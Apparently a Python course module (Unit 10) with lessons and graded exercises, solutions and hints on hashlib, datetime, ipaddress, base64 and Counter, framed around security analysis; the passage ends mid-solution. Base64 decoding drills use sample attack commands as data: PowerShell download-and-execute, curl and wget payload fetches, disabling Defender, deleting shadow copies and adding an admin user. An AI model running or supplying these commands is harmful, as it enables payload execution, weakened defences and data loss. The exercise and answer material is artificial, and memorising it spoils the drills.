"""Unit 10 - The standard library: import, hashlib, datetime, ipaddress, base64, collections.Counter."""
import hashlib

from .course import Ex, Lesson, Unit, q, extend
from . import data as D

# ------------------------------------------------------------------ 10.1 import
L1 = Lesson("10.1", "Modules and import", """
Python comes with a huge **standard library**: modules for hashing, dates, IP addresses, JSON, networking, and more - already installed,
no downloads. You load one with `import`:

```python run
import math
print(math.ceil(7 / 2))        # module.name
from math import floor          # or take one name out of it
print(floor(3.9))
import statistics as st         # or give it a short nickname
print(st.mean([3, 7, 8]))
```

| Module | For |
|---|---|
| `pathlib`, `os` | files and folders |
| `hashlib` | MD5, SHA-1, SHA-256 hashes |
| `datetime` | dates, times, differences between them |
| `ipaddress` | IPs and networks (is it private? is it in this subnet?) |
| `base64` | encoding/decoding Base64 |
| `collections` | `Counter` for counting, and more |
| `re` | regular expressions (Unit 11) |
| `csv`, `json` | data formats (Unit 12) |
| `socket` | networking (Unit 13) |

Put imports at the **top** of your script. Before writing something yourself, check whether the standard library already does it - it's
tested, fast, and handles the edge cases you'd miss.
""", [
    Ex("10.1a", "write", "Round up the batches", "A scanner checks hosts in batches of `size`. Print how many batches are needed for `hosts` hosts. Use `math.ceil`.",
       make=lambda r: {"h": r.randrange(10, 500), "s": r.choice([8, 16, 25, 32, 50])}, given=lambda v: f"hosts = {v['h']}\nsize = {v['s']}",
       solution="import math\n\nprint(math.ceil(hosts / size))", hints=["import math at the top.", "math.ceil() rounds UP to a whole number."]),
    Ex("10.1b", "write", "Median response time", "Print the median of `times` using the `statistics` module.",
       make=lambda r: {"t": [r.randrange(20, 900) for _ in range(r.randrange(3, 9))]}, given=lambda v: f"times = {q(v['t'])}",
       solution="import statistics\n\nprint(statistics.median(times))", hints=["import statistics", "statistics.median(times)"]),
], key=["import module / from module import name / import module as nick", "The standard library is already installed", "Imports go at the top"])

# ------------------------------------------------------------------ 10.2 hashlib
L2 = Lesson("10.2", "Hashing with hashlib", """
A **hash** is a fixed-length fingerprint of data. Change one byte and the hash changes completely. Analysts use hashes to identify malware
(look it up on a threat-intel site), to prove evidence wasn't altered, and to spot known-bad files.

```python run
import hashlib

text = "invoice.exe"
print(hashlib.sha256(text.encode()).hexdigest())
print(hashlib.md5(text.encode()).hexdigest())
```

Hash functions work on **bytes**, not text: `.encode()` turns a string into bytes (UTF-8). `.hexdigest()` gives the familiar hex string.

To hash a **file**, open it in binary mode (`"rb"`) and hash its bytes:

```python
with open("sample.bin", "rb") as f:
    print(hashlib.sha256(f.read()).hexdigest())
```

(For huge files, read and `.update()` the hash in chunks - same result, less memory.)

MD5 and SHA-1 are broken for security purposes (collisions can be made on purpose), but still common in threat feeds; SHA-256 is the standard.
""", [
    Ex("10.2a", "write", "SHA-256 of a string", "Print the SHA-256 hex digest of `text`.",
       make=lambda r: {"t": r.choice(["update.exe", "payload", D.user(r) + "@" + D.domain(r), "hunter2", D.url(r)])}, given=lambda v: f"text = {q(v['t'])}",
       solution="import hashlib\n\nprint(hashlib.sha256(text.encode()).hexdigest())", hints=["Hashes need bytes: text.encode().", "hashlib.sha256(...).hexdigest()"]),
    Ex("10.2b", "write", "Hash a file", "Print the MD5 hex digest of the file `sample.bin` (read it in binary mode).",
       make=lambda r: {"c": "".join(r.choice("abcdefghij0123456789") for _ in range(r.randrange(20, 200)))}, files=lambda v: {"sample.bin": v["c"]},
       solution='import hashlib\n\nwith open("sample.bin", "rb") as f:\n    print(hashlib.md5(f.read()).hexdigest())', hints=['Open with "rb" to get bytes.', "hashlib.md5(f.read()).hexdigest()"]),
    Ex("10.2c", "write", "Known bad?", "`bad_hashes` is a set of SHA-256 hashes from a threat feed. Hash each file named in `files` and print `<name> BAD` or `<name> ok`.",
       make=lambda r: (lambda fs: {"fs": fs, "bad": [hashlib.sha256(fs[n].encode()).hexdigest() for n in r.sample(sorted(fs), 1)] + [D.sha256(r)]})(
           {n: "MZ" + "".join(r.choice("abcdef0123") for _ in range(r.randrange(30, 90))) for n in r.sample(["a.exe", "b.dll", "c.ps1", "d.js"], 3)}),
       given=lambda v: f"files = {q(sorted(v['fs']))}\nbad_hashes = set({q(v['bad'])})", files=lambda v: v["fs"],
       solution='import hashlib\n\nfor name in files:\n    with open(name, "rb") as f:\n        h = hashlib.sha256(f.read()).hexdigest()\n    if h in bad_hashes:\n        print(name, "BAD")\n    else:\n        print(name, "ok")',
       hints=['Hash each file\'s bytes ("rb").', "Check the hex digest with in bad_hashes."]),
    Ex("10.2d", "mcq", "Why .encode()?", 'Why does `hashlib.sha256("abc")` fail, while `hashlib.sha256("abc".encode())` works?',
       options=["Hash functions take bytes, not text", "The string is too short", "sha256 needs a file name", "Strings must be uppercase"], answer=0,
       why="Hashes work on raw bytes. .encode() converts the text to bytes (UTF-8 by default); files opened with \"rb\" already give bytes."),
], key=["hashlib.sha256(data_bytes).hexdigest()", "text.encode() makes bytes; open(name, \"rb\") reads bytes", "SHA-256 for security; MD5/SHA-1 still appear in feeds"])

# ------------------------------------------------------------------ 10.3 datetime
L3 = Lesson("10.3", "Dates and times with datetime", """
Logs are all about **when**. `datetime` turns timestamp text into objects you can compare and subtract:

```python run
from datetime import datetime, timedelta

a = datetime.strptime("2026-03-14 02:11:09", "%Y-%m-%d %H:%M:%S")
b = datetime.strptime("2026-03-14 02:15:39", "%Y-%m-%d %H:%M:%S")
gap = b - a                       # a timedelta
print(gap, gap.total_seconds())
print(a.hour, a.strftime("%d %b %Y"))
print(a + timedelta(hours=1))
```

`strptime` = string **p**arse time (text → datetime); `strftime` = string **f**ormat time (datetime → text). The format codes:

| Code | Means | Example |
|---|---|---|
| `%Y` `%m` `%d` | year, month, day | 2026 03 14 |
| `%H` `%M` `%S` | hour (24h), minute, second | 02 11 09 |
| `%b` | short month name | Mar |
| `%a` | short weekday | Sat |

Comparing datetimes (`a < b`) and sorting them works as you'd expect - unlike sorting raw strings in other formats.
""", [
    Ex("10.3a", "write", "Seconds between events", "`first` and `last` are timestamps like `2026-03-14 02:11:09`. Print how many seconds apart they are, as a whole number.",
       make=lambda r: (lambda d, h: {"a": f"{d} {h:02d}:{r.randrange(60):02d}:{r.randrange(60):02d}", "b": f"{d} {h + r.randrange(0, 3):02d}:{r.randrange(60):02d}:{r.randrange(60):02d}"})(D.date_str(r), r.randrange(0, 20)),
       given=lambda v: f"first = {q(min(v['a'], v['b']))}\nlast = {q(max(v['a'], v['b']))}",
       solution='from datetime import datetime\n\nfmt = "%Y-%m-%d %H:%M:%S"\ngap = datetime.strptime(last, fmt) - datetime.strptime(first, fmt)\nprint(int(gap.total_seconds()))',
       hints=['Parse both with datetime.strptime(text, "%Y-%m-%d %H:%M:%S").', "Subtract them, then int(gap.total_seconds())."]),
    Ex("10.3b", "write", "Logins after hours", "`stamps` is a list of login timestamps. Print the ones whose hour is before 7 or 20 and later, one per line.",
       make=lambda r: {"s": [f"{D.date_str(r)} {D.time_str(r)}" for _ in range(r.randrange(4, 9))]}, given=lambda v: f"stamps = {q(v['s'])}",
       solution='from datetime import datetime\n\nfor s in stamps:\n    t = datetime.strptime(s, "%Y-%m-%d %H:%M:%S")\n    if t.hour < 7 or t.hour >= 20:\n        print(s)',
       hints=["Parse each one, then check t.hour.", "if t.hour < 7 or t.hour >= 20:"], cases=[{"s": ["2026-01-01 06:59:59", "2026-01-01 07:00:00", "2026-01-01 20:00:00"]}]),
    Ex("10.3c", "write", "Reformat for the report", "`stamp` is like `2026-03-14 02:11:09`. Print it as `14 Mar 2026, 02:11`.",
       make=lambda r: {"s": f"{D.date_str(r)} {D.time_str(r)}"}, given=lambda v: f"stamp = {q(v['s'])}",
       solution='from datetime import datetime\n\nt = datetime.strptime(stamp, "%Y-%m-%d %H:%M:%S")\nprint(t.strftime("%d %b %Y, %H:%M"))', hints=["Parse with strptime, format with strftime.", '"%d %b %Y, %H:%M"']),
    Ex("10.3d", "write", "Burst detector", "`stamps` is a sorted list of failed-login timestamps. Print `BURST` if any two **consecutive** ones are 10 seconds apart or less, otherwise `calm`.",
       make=lambda r: (lambda base: {"s": [f"2026-05-01 {base:02d}:{m:02d}:{sec:02d}" for m, sec in sorted((r.randrange(60), r.randrange(60)) for _ in range(r.randrange(3, 7)))]})(r.randrange(24)),
       given=lambda v: f"stamps = {q(v['s'])}",
       solution='from datetime import datetime\n\ntimes = [datetime.strptime(s, "%Y-%m-%d %H:%M:%S") for s in stamps]\nburst = False\nfor i in range(1, len(times)):\n    if (times[i] - times[i - 1]).total_seconds() <= 10:\n        burst = True\nprint("BURST" if burst else "calm")',
       hints=["Parse them all into a list first.", "Compare each one with the one before it: times[i] - times[i - 1].", '"BURST" if burst else "calm" picks one of two values.'],
       cases=[{"s": ["2026-05-01 01:00:00", "2026-05-01 01:00:10"]}, {"s": ["2026-05-01 01:00:00", "2026-05-01 01:00:11"]}]),
], key=["datetime.strptime(text, fmt) parses; .strftime(fmt) formats", "%Y-%m-%d %H:%M:%S", "b - a gives a timedelta; .total_seconds()", "x if cond else y picks a value"])

# ------------------------------------------------------------------ 10.4 ipaddress
L4 = Lesson("10.4", "IP addresses with ipaddress", """
Remember the IP validator you built in Unit 7? The `ipaddress` module does it properly - including IPv6 and every special range:

```python run
import ipaddress

ip = ipaddress.ip_address("10.4.20.7")
print(ip.is_private, ip.is_global, ip.version)

net = ipaddress.ip_network("10.4.0.0/16")
print(ip in net)
print(net.num_addresses)

try:
    ipaddress.ip_address("300.1.1.1")
except ValueError:
    print("not an IP")
```

That last part is how you **validate** an IP: `ip_address()` raises `ValueError` for anything that isn't one.

Checking "is this IP inside our subnets?" is a daily task: allowlists, VPN pools, cloud ranges, scoping a scan.
""", [
    Ex("10.4a", "write", "Private or public", "For each address in `ips`, print `<ip> private`, `<ip> public`, or `<ip> invalid`. Use `ipaddress`.",
       make=lambda r: {"i": [r.choice([D.private_ip(r), D.public_ip(r), "999.1.1.1", "localhost", D.public_ip(r)]) for _ in range(r.randrange(3, 7))]}, given=lambda v: f"ips = {q(v['i'])}",
       solution='import ipaddress\n\nfor s in ips:\n    try:\n        ip = ipaddress.ip_address(s)\n    except ValueError:\n        print(s, "invalid")\n        continue\n    print(s, "private" if ip.is_private else "public")',
       hints=["ipaddress.ip_address(s) raises ValueError for bad input.", "ip.is_private is True or False."], cases=[{"i": ["10.0.0.1", "8.8.8.8", "x"]}]),
    Ex("10.4b", "write", "Inside our network?", "`office` is a network like `10.20.0.0/16`. Print each IP in `logins` that is **outside** it.",
       make=lambda r: (lambda a: {"n": f"10.{a}.0.0/16", "l": [r.choice([f"10.{a}.{r.randrange(256)}.{r.randrange(1, 255)}", D.public_ip(r), D.private_ip(r)]) for _ in range(r.randrange(4, 8))]})(r.randrange(256)),
       given=lambda v: f"office = {q(v['n'])}\nlogins = {q(v['l'])}",
       solution='import ipaddress\n\nnet = ipaddress.ip_network(office)\nfor s in logins:\n    if ipaddress.ip_address(s) not in net:\n        print(s)',
       hints=["ipaddress.ip_network(office) makes the network.", "ip_address(s) not in net"]),
    Ex("10.4c", "write", "How big is the subnet?", "Print how many addresses are in the network `cidr`.",
       make=lambda r: {"c": f"10.{r.randrange(256)}.{r.randrange(256)}.0/{r.choice([22, 24, 26, 28, 30])}"}, given=lambda v: f"cidr = {q(v['c'])}",
       solution="import ipaddress\n\nprint(ipaddress.ip_network(cidr).num_addresses)", hints=["ip_network(cidr).num_addresses"]),
], key=["ipaddress.ip_address(s) - ValueError if invalid", ".is_private / .is_global", "ip in ipaddress.ip_network(\"10.0.0.0/8\")"])

# ------------------------------------------------------------------ 10.5 base64 and Counter
L5 = Lesson("10.5", "base64 and collections.Counter", """
**Base64** turns bytes into plain letters and digits so they survive email, URLs and command lines. Attackers love it for hiding
payloads - e.g. PowerShell's `-EncodedCommand`. Decoding it is everyday analyst work:

```python run
import base64

blob = base64.b64encode("whoami /all".encode()).decode()
print(blob)
print(base64.b64decode(blob).decode())
```

(PowerShell's encoded commands are UTF-16LE: decode them with `.decode("utf-16-le")` instead.)

**Counter** does the counting-with-a-dict pattern for you, and ranks too:

```python run
from collections import Counter

ips = ["8.8.8.8", "1.1.1.1", "8.8.8.8", "9.9.9.9", "8.8.8.8", "1.1.1.1"]
c = Counter(ips)
print(c["8.8.8.8"])
print(c.most_common(2))
```

`most_common()` sorts by count (ties stay in first-seen order).
""", [
    Ex("10.5a", "write", "Decode the payload", "`blob` is Base64-encoded text from a suspicious command line. Print the decoded text.",
       make=lambda r: {"b": __import__("base64").b64encode(r.choice(["whoami /all", "net user admin P@ss /add", f"curl http://{D.domain(r, True)}/a.ps1", "vssadmin delete shadows /all"]).encode()).decode()},
       given=lambda v: f"blob = {q(v['b'])}", solution="import base64\n\nprint(base64.b64decode(blob).decode())", hints=["base64.b64decode(blob) gives bytes.", ".decode() turns bytes back into text."]),
    Ex("10.5b", "write", "Encode it", "Print `cmd` encoded as Base64 (as text).",
       make=lambda r: {"c": r.choice(["ipconfig /all", "Get-Process", f"ping {D.public_ip(r)}", "systeminfo"])}, given=lambda v: f"cmd = {q(v['c'])}",
       solution="import base64\n\nprint(base64.b64encode(cmd.encode()).decode())", hints=["Encode the text to bytes first, then b64encode.", ".decode() at the end makes it text."]),
    Ex("10.5c", "write", "Top 3 with Counter", "`users` lists the user of every failed login. Print the 3 most common as `<user> <count>`, one per line.",
       make=lambda r: (lambda us: {"u": [r.choices(us, weights=[8, 5, 3, 2, 1])[0] for _ in range(r.randrange(8, 20))]})(D.users(r, 5)), given=lambda v: f"users = {q(v['u'])}",
       solution="from collections import Counter\n\nfor user, n in Counter(users).most_common(3):\n    print(user, n)", hints=["Counter(users) counts them all.", ".most_common(3) gives the top 3 (user, count) pairs."]),
], key=["base64.b64decode(blob).decode() / base64.b64encode(text.encode()).decode()", "PowerShell -EncodedCommand is UTF-16LE", "Counter(items).most_common(n)"])

# ================================================================== more practice (content version 3)
import base64 as _b64

STAMP = '"%Y-%m-%d %H:%M:%S"'


def _stamp(r):
    return f"{D.date_str(r)} {D.time_str(r)}"


extend(L1, [
    Ex("10.1c", "write", "Password search space", "A password is `length` characters from a set of `charset` possible characters. Print its strength in bits: `length * log2(charset)`, rounded to 1 place. Use `math.log2`.",
       make=lambda r: {"l": r.randrange(6, 20), "c": r.choice([10, 26, 36, 62, 94])}, given=lambda v: f"length = {v['l']}\ncharset = {v['c']}",
       solution="import math\n\nprint(round(length * math.log2(charset), 1))", hints=["import math", "math.log2(charset) is the bits per character."], v=3),
    Ex("10.1d", "write", "Import just one name", "Print the mean of `latencies` rounded to 1 place. Import only `mean` from `statistics` (`from ... import ...`).",
       make=lambda r: {"t": [r.randrange(5, 400) for _ in range(r.randrange(3, 8))]}, given=lambda v: f"latencies = {q(v['t'])}",
       solution="from statistics import mean\n\nprint(round(mean(latencies), 1))", hints=["from statistics import mean", "Then call mean() directly - no statistics. in front."], v=3),
    Ex("10.1e", "write", "Extensions with os.path", "Print the extension of each file in `files` (like `.exe`), one per line. Use `os.path.splitext`.",
       make=lambda r: {"f": r.sample(["invoice.pdf.exe", "notes.txt", "setup.msi", "photo.jpeg", "run.ps1", "archive.tar.gz"], r.randrange(3, 6))}, given=lambda v: f"files = {q(v['f'])}",
       solution="import os\n\nfor f in files:\n    print(os.path.splitext(f)[1])",
       hints=["os.path.splitext(name) returns (rest, extension).", "Index [1] is the extension - only the last one."], v=3),
    Ex("10.1f", "write", "Count the symbols", "Print how many characters of `pw` are punctuation. Use the `string` module's `string.punctuation`.",
       make=lambda r: {"p": "".join(r.choice("abcXYZ123!@#$%_-") for _ in range(r.randrange(8, 16)))}, given=lambda v: f"pw = {q(v['p'])}",
       solution="import string\n\ncount = 0\nfor ch in pw:\n    if ch in string.punctuation:\n        count += 1\nprint(count)",
       hints=["string.punctuation is a string of all the symbols.", "ch in string.punctuation"], v=3),
])

extend(L2, [
    Ex("10.2e", "write", "SHA-1 of a string", "Print the SHA-1 hex digest of `text`.",
       make=lambda r: {"t": r.choice([D.user(r), D.url(r), "Summer2026!", D.host(r)])}, given=lambda v: f"text = {q(v['t'])}",
       solution="import hashlib\n\nprint(hashlib.sha1(text.encode()).hexdigest())", hints=["Same pattern, different function.", "hashlib.sha1(text.encode()).hexdigest()"], v=3),
    Ex("10.2f", "write", "Was it changed?", "Print `identical` if `original.bin` and `copy.bin` have the same SHA-256, otherwise `different`.",
       make=lambda r: (lambda c: {"a": c, "b": r.choice([c, c[:-1] + "!"])})("".join(r.choice("abcdef0123") for _ in range(r.randrange(30, 99)))),
       files=lambda v: {"original.bin": v["a"], "copy.bin": v["b"]},
       solution='import hashlib\n\ndef sha(name):\n    with open(name, "rb") as f:\n        return hashlib.sha256(f.read()).hexdigest()\n\nif sha("original.bin") == sha("copy.bin"):\n    print("identical")\nelse:\n    print("different")',
       hints=["A small function that hashes a file saves repeating yourself.", "Compare the two hex digests with ==."], cases=[{"a": "x", "b": "x"}, {"a": "x", "b": "y"}], v=3),
    Ex("10.2g", "write", "Short fingerprints", "For each password in `pws`, print the first 10 characters of its SHA-256 hex digest, then the password, like `5e884898da password`.",
       make=lambda r: {"p": r.sample(["password", "letmein", "Summer2026!", "admin", "qwerty", "dragon"], r.randrange(2, 5))}, given=lambda v: f"pws = {q(v['p'])}",
       solution="import hashlib\n\nfor pw in pws:\n    print(hashlib.sha256(pw.encode()).hexdigest()[:10], pw)",
       hints=["hexdigest() is a string - slice it.", "[:10] keeps the first 10 characters."], v=3),
    Ex("10.2h", "write", "Hash in chunks", "Print the SHA-256 of `big.bin`, reading it **64 bytes at a time** with `f.read(64)` and `h.update(chunk)` until `read()` gives back empty bytes.",
       make=lambda r: {"c": "".join(r.choice("ABCDEFxyz0123456789") for _ in range(r.randrange(150, 600)))}, files=lambda v: {"big.bin": v["c"]},
       solution='import hashlib\n\nh = hashlib.sha256()\nwith open("big.bin", "rb") as f:\n    while True:\n        chunk = f.read(64)\n        if not chunk:\n            break\n        h.update(chunk)\nprint(h.hexdigest())',
       hints=["h = hashlib.sha256() makes an empty hash to feed.", "while True: read a chunk; break when it's empty; otherwise h.update(chunk)."], v=3),
])

extend(L3, [
    Ex("10.3e", "write", "Lockout ends", "An account was locked at `locked` for `minutes` minutes. Print when the lockout ends, in the same format. Use `timedelta`.",
       make=lambda r: {"l": _stamp(r), "m": r.choice([15, 30, 45, 90, 600])}, given=lambda v: f"locked = {q(v['l'])}\nminutes = {v['m']}",
       solution=f'from datetime import datetime, timedelta\n\nfmt = {STAMP}\nt = datetime.strptime(locked, fmt) + timedelta(minutes=minutes)\nprint(t.strftime(fmt))',
       hints=["timedelta(minutes=minutes) is a length of time you can add.", "Format the result back with the same format string."], v=3),
    Ex("10.3f", "write", "What day was it?", "Print the full weekday name (like `Saturday`) for `stamp`. The format code is `%A`.",
       make=lambda r: {"s": _stamp(r)}, given=lambda v: f"stamp = {q(v['s'])}",
       solution=f'from datetime import datetime\n\nprint(datetime.strptime(stamp, {STAMP}).strftime("%A"))',
       hints=["Parse, then format with %A.", 'strftime("%A")'], v=3),
    Ex("10.3g", "write", "Newest event", "`stamps` holds timestamps in no particular order, in the format `14/03/2026 02:11:09` (day first). Print the newest one, as written.",
       make=lambda r: {"s": [f"{r.randrange(1, 29):02d}/{r.randrange(1, 13):02d}/2026 {D.time_str(r)}" for _ in range(r.randrange(3, 7))]}, given=lambda v: f"stamps = {q(v['s'])}",
       solution='from datetime import datetime\n\nprint(max(stamps, key=lambda s: datetime.strptime(s, "%d/%m/%Y %H:%M:%S")))',
       hints=["Day-first text doesn't sort correctly as a string - parse it.", 'max(stamps, key=lambda s: datetime.strptime(s, "%d/%m/%Y %H:%M:%S"))'],
       cases=[{"s": ["02/01/2026 00:00:00", "01/02/2026 00:00:00"]}], v=3),
])

extend(L4, [
    Ex("10.4d", "write", "Every usable address", "Print every usable host address in the small network `cidr`, one per line. Use `.hosts()`.",
       make=lambda r: {"c": f"192.168.{r.randrange(256)}.{r.choice([0, 8, 16, 64])}/{r.choice([29, 30])}"}, given=lambda v: f"cidr = {q(v['c'])}",
       solution="import ipaddress\n\nfor ip in ipaddress.ip_network(cidr).hosts():\n    print(ip)", hints=["ip_network(cidr).hosts() skips the network and broadcast addresses.", "Loop and print each one."], v=3),
    Ex("10.4e", "write", "Which site?", "`sites` maps site names to networks. For each IP in `ips`, print `<ip> <site>`, or `<ip> unknown` if it's in none of them.",
       make=lambda r: (lambda a, b: {"s": {"HQ": f"10.{a}.0.0/16", "Branch": f"172.{b}.0.0/16"}, "i": [r.choice([f"10.{a}.{r.randrange(256)}.{r.randrange(1, 255)}", f"172.{b}.{r.randrange(256)}.{r.randrange(1, 255)}", D.public_ip(r)]) for _ in range(r.randrange(3, 6))]})(r.randrange(256), r.randrange(16, 32)),
       given=lambda v: f"sites = {q(v['s'])}\nips = {q(v['i'])}",
       solution='import ipaddress\n\nfor s in ips:\n    ip = ipaddress.ip_address(s)\n    where = "unknown"\n    for name, cidr in sites.items():\n        if ip in ipaddress.ip_network(cidr):\n            where = name\n    print(s, where)',
       hints=["Loop over sites.items() for each IP.", 'Start each IP with where = "unknown" and replace it on a match.'], v=3),
    Ex("10.4f", "write", "Sort IPs the easy way", "Print the addresses in `ips` sorted numerically, one per line. Use `ipaddress.ip_address` as the sort key.",
       make=lambda r: {"i": [f"10.{r.randrange(0, 3)}.{r.randrange(0, 3)}.{r.randrange(1, 200)}" for _ in range(r.randrange(4, 8))]}, given=lambda v: f"ips = {q(v['i'])}",
       solution="import ipaddress\n\nfor ip in sorted(ips, key=ipaddress.ip_address):\n    print(ip)",
       hints=["IP address objects compare numerically.", "key=ipaddress.ip_address - the function itself, no brackets."], cases=[{"i": ["10.0.0.10", "10.0.0.9"]}], v=3),
])

extend(L5, [
    Ex("10.5d", "write", "Decode PowerShell", "`blob` came from `powershell -EncodedCommand`. Decode it (it's UTF-16LE text) and print the command.",
       make=lambda r: {"b": _b64.b64encode(r.choice(["Get-LocalUser", "IEX (New-Object Net.WebClient).DownloadString('http://" + D.domain(r, True) + "/a')", "Set-MpPreference -DisableRealtimeMonitoring $true", "whoami /priv"]).encode("utf-16-le")).decode()},
       given=lambda v: f"blob = {q(v['b'])}", solution='import base64\n\nprint(base64.b64decode(blob).decode("utf-16-le"))',
       hints=["b64decode first, as usual.", '.decode("utf-16-le") instead of plain .decode().'], v=3),
    Ex("10.5e", "write", "Counter lookups", "`ports` lists the destination port of every connection. Print how many went to `port`, then on the next line how many **different** ports there were. Use `Counter`.",
       make=lambda r: (lambda ps: {"p": ps, "x": r.choice(ps + [9999])})([r.choice([22, 80, 443, 445, 3389]) for _ in range(r.randrange(5, 12))]),
       given=lambda v: f"ports = {q(v['p'])}\nport = {v['x']}",
       solution="from collections import Counter\n\nc = Counter(ports)\nprint(c[port])\nprint(len(c))",
       hints=["A Counter gives 0 for things it never saw - no KeyError.", "len(c) is how many different keys."], v=3),
    Ex("10.5f", "write", "Noisiest source", "`log` holds SSH lines. Using `Counter`, print the IP (word 8) with the most **Failed** logins and its count, like `203.0.113.9 4`.",
       make=lambda r: (lambda pool: {"l": "\n".join([D.auth_line(r, ok=False, src=pool[0])] * 2 + [D.auth_line(r, src=r.choice(pool)) for _ in range(r.randrange(4, 9))])})([D.public_ip(r) for _ in range(3)]),
       given=lambda v: f"log = {q(v['l'])}",
       solution='from collections import Counter\n\nc = Counter(line.split()[8] for line in log.splitlines() if line.split()[3] == "Failed")\nip, n = c.most_common(1)[0]\nprint(ip, n)',
       hints=["Feed Counter only the IPs of Failed lines.", "most_common(1)[0] is the top (ip, count) pair."], v=3),
])

L6 = Lesson("10.6", "Unit review: standard library drills", """
No new reading - just reps. Reach for the module that already does the job: hashes, timestamps, IP ranges, Base64 and counting.
""", [
    Ex("10.6a", "write", "Hash inventory", "For every file in the `drop` folder (sorted by name), print `<name> <first 16 characters of its SHA-256>`.",
       make=lambda r: {"f": {n: "".join(r.choice("abcdef0123") for _ in range(r.randrange(10, 80))) for n in r.sample(["a.exe", "b.dll", "c.js", "d.vbs", "e.lnk"], 3)}},
       files=lambda v: {f"drop/{n}": t for n, t in v["f"].items()},
       solution='import hashlib\nfrom pathlib import Path\n\nfor p in sorted(Path("drop").glob("*")):\n    print(p.name, hashlib.sha256(p.read_bytes()).hexdigest()[:16])',
       hints=["p.read_bytes() reads a file as bytes in one call.", "Slice the hex digest: [:16]."], v=3),
    Ex("10.6b", "write", "Session lengths", "`sessions` is a list of `(user, start, end)` tuples with timestamps. Print `<user> <minutes>` for each, minutes as a whole number (rounded down).",
       make=lambda r: {"s": [(u, f"2026-04-02 {h:02d}:{m:02d}:00", f"2026-04-02 {h + r.randrange(0, 4):02d}:{r.randrange(m, 60):02d}:30") for u, h, m in [(D.user(r), r.randrange(0, 19), r.randrange(0, 50)) for _ in range(r.randrange(2, 5))]]},
       given=lambda v: f"sessions = {q(v['s'])}",
       solution=f'from datetime import datetime\n\nfmt = {STAMP}\nfor user, start, end in sessions:\n    gap = datetime.strptime(end, fmt) - datetime.strptime(start, fmt)\n    print(user, int(gap.total_seconds() // 60))',
       hints=["Subtract the two parsed times.", "total_seconds() // 60 gives whole minutes."], v=3),
    Ex("10.6c", "write", "External connections", "`conns` is a list of destination IPs. Using `Counter` and `ipaddress`, print each **public** IP and how many times it was contacted, most first (ties in first-seen order), like `203.0.113.9 3`.",
       make=lambda r: (lambda pub: {"c": [r.choice(pub + [D.private_ip(r)]) for _ in range(r.randrange(5, 12))]})([D.public_ip(r) for _ in range(3)]),
       given=lambda v: f"conns = {q(v['c'])}",
       solution="import ipaddress\nfrom collections import Counter\n\nc = Counter(ip for ip in conns if not ipaddress.ip_address(ip).is_private)\nfor ip, n in c.most_common():\n    print(ip, n)",
       hints=["Filter with ipaddress.ip_address(ip).is_private.", "most_common() with no number gives them all, ranked."], v=3),
    Ex("10.6d", "write", "Decode and check", "`blobs` is a list of Base64 strings. Decode each one and print it, but put `!! ` in front of any that contain `http`.",
       make=lambda r: {"b": [_b64.b64encode(t.encode()).decode() for t in r.sample(["whoami", f"curl http://{D.domain(r, True)}/x", "dir C:\\\\", f"wget http://{D.public_ip(r)}/p.sh", "hostname"], 3)]},
       given=lambda v: f"blobs = {q(v['b'])}",
       solution='import base64\n\nfor b in blobs:\n    text = base64.b64decode(b).decode()\n    if "http" in text:\n        print("!!", text)\n    else:\n        print(text)',
       hints=["Decode, then check the text with in.", 'print("!!", text) adds the space for you.'], v=3),
    Ex("10.6e", "write", "Events per hour", "`stamps` is a list of timestamps. Using `Counter`, print how many events happened in each hour, hours in order, like `02 3`.",
       make=lambda r: {"s": [f"2026-06-01 {r.choice([1, 2, 2, 3, 14]):02d}:{r.randrange(60):02d}:{r.randrange(60):02d}" for _ in range(r.randrange(4, 10))]},
       given=lambda v: f"stamps = {q(v['s'])}",
       solution=f'from collections import Counter\nfrom datetime import datetime\n\nc = Counter(datetime.strptime(s, {STAMP}).strftime("%H") for s in stamps)\nfor hour in sorted(c):\n    print(hour, c[hour])',
       hints=['strftime("%H") gives the hour as two digits.', "Loop over sorted(c) to go in hour order."], v=3),
    Ex("10.6f", "write", "Valid, private, in scope", "`scope` is a network. For each item in `targets`, print `<item> invalid`, `<item> out of scope`, or `<item> ok`.",
       make=lambda r: (lambda a: {"s": f"10.{a}.0.0/24", "t": [r.choice([f"10.{a}.0.{r.randrange(1, 255)}", f"10.{a}.1.{r.randrange(1, 255)}", "10.0.0.300", D.public_ip(r), "host1"]) for _ in range(r.randrange(3, 7))]})(r.randrange(256)),
       given=lambda v: f"scope = {q(v['s'])}\ntargets = {q(v['t'])}",
       solution='import ipaddress\n\nnet = ipaddress.ip_network(scope)\nfor t in targets:\n    try:\n        ip = ipaddress.ip_address(t)\n    except ValueError:\n        print(t, "invalid")\n        continue\n    if ip in net:\n        print(t, "ok")\n    else:\n        print(t, "out of scope")',
       hints=["ip_address() raises ValueError for anything that isn't an IP.", "Then check ip in net."], cases=[{"s": "10.0.0.0/24", "t": ["10.0.0.5", "10.0.1.5", "x"]}], v=3),
], v=3)


# ------------------------------------------------------------------ Unit 10 project
def _p10_make(r):
    names = r.sample(["tools/psexec.exe", "tools/nmap.exe", "docs/report.pdf", "temp/update.exe", "temp/run.ps1", "home/notes.txt", "home/pic.png"], 5)
    files = {n: ("MZ" if n.endswith(".exe") else "") + "".join(r.choice("abcdefghijklmnop0123456789") for _ in range(r.randrange(40, 200))) for n in names}
    bad = [hashlib.sha256(files[n].encode()).hexdigest() for n in r.sample(names, 2)] + [D.sha256(r)]
    return {"files": files, "bad": bad}


P10 = Ex("p10", "write", "Project: File hash inventory", """
Incident response wants a fingerprint of every file in the `evidence` folder, checked against a threat-intel feed.

The file `known_bad.txt` (next to your script, not in `evidence`) lists one SHA-256 hash per line.

For every file anywhere under `evidence` (use `rglob("*")` and keep only files), in **sorted** order by path, print:

```
evidence/temp/update.exe  2c26b46b68ff  412 bytes  BAD
```

- the path with forward slashes, left-aligned in 28 characters
- the first 12 characters of its SHA-256, then two spaces
- its size in bytes, then two spaces
- `BAD` if its hash is in `known_bad.txt`, otherwise `ok`

Then print `Files: N, bad: M`.
""", make=_p10_make, files=lambda v: dict({f"evidence/{n}": t for n, t in v["files"].items()}, **{"known_bad.txt": "\n".join(v["bad"]) + "\n"}),
       solution='import hashlib\nfrom pathlib import Path\n\nwith open("known_bad.txt", encoding="utf-8") as f:\n    bad = set(line.strip() for line in f if line.strip())\n'
                'total = 0\nflagged = 0\nfor p in sorted(Path("evidence").rglob("*")):\n    if not p.is_file():\n        continue\n    data = p.read_bytes()\n'
                '    h = hashlib.sha256(data).hexdigest()\n    verdict = "BAD" if h in bad else "ok"\n    total += 1\n    if verdict == "BAD":\n        flagged += 1\n'
